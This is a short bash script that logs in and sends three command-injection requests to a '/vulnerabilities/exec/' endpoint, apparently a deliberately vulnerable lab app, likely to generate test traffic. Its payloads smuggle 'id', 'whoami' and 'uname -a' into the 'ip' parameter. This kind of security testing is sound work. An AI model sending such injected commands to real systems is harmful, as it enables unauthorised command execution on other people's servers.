#!/usr/bin/env bash
set -euo pipefail

source "$(dirname "$0")/lib.sh"
attack_login

echo "[+] Command injection"
# ip=127.0.0.1;id
hit_post "semicolon id" "${ATTACK_BASE_URL}/vulnerabilities/exec/?ip=127.0.0.1%3Bid"
# ip=127.0.0.1|whoami
hit_post "pipe whoami" "${ATTACK_BASE_URL}/vulnerabilities/exec/?ip=127.0.0.1%7Cwhoami"
# ip=127.0.0.1&&uname -a
hit_post "AND uname" "${ATTACK_BASE_URL}/vulnerabilities/exec/?ip=127.0.0.1%26%26uname%20-a"
